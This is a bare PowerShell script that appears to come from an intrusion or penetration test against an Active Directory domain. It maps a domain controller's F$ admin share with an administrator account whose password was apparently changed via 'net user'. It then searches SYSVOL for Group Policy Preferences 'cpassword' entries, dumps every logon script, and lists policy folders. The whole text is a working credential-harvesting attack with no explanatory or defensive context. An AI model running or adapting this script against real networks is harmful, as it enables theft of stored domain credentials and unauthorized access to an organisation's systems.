$ErrorActionPreference='Continue'
net use F: \\10.10.1.10\F$ /user:corp.mizanchain.com\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1 | Out-Null
$base='F:\SYSVOL\sysvol\corp.mizanchain.com'
$all = Get-ChildItem $base -Recurse -File -Force -ErrorAction SilentlyContinue
"TOTALFILES=" + $all.Count
$all | Select -First 60 FullName,Length | % { "$($_.Length)  $($_.FullName)" }
"==GPP=="
foreach($f in $all | Where-Object {$_.Extension -eq '.xml'}){ $m=Select-String -Path $f.FullName -Pattern 'cpassword' -SimpleMatch -ErrorAction SilentlyContinue; if($m){ "FILE "+$f.FullName; ($m.Line -replace '\s+',' ' | Select -First 3) } }
"==SCRIPTS=="
Get-ChildItem "$base\scripts" -Recurse -File -ErrorAction SilentlyContinue | % { "FILE $($_.FullName) ($($_.Length))"; Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue }
"==POLICYDIRS=="
Get-ChildItem "$base\Policies" -Directory -ErrorAction SilentlyContinue | Select -First 20 Name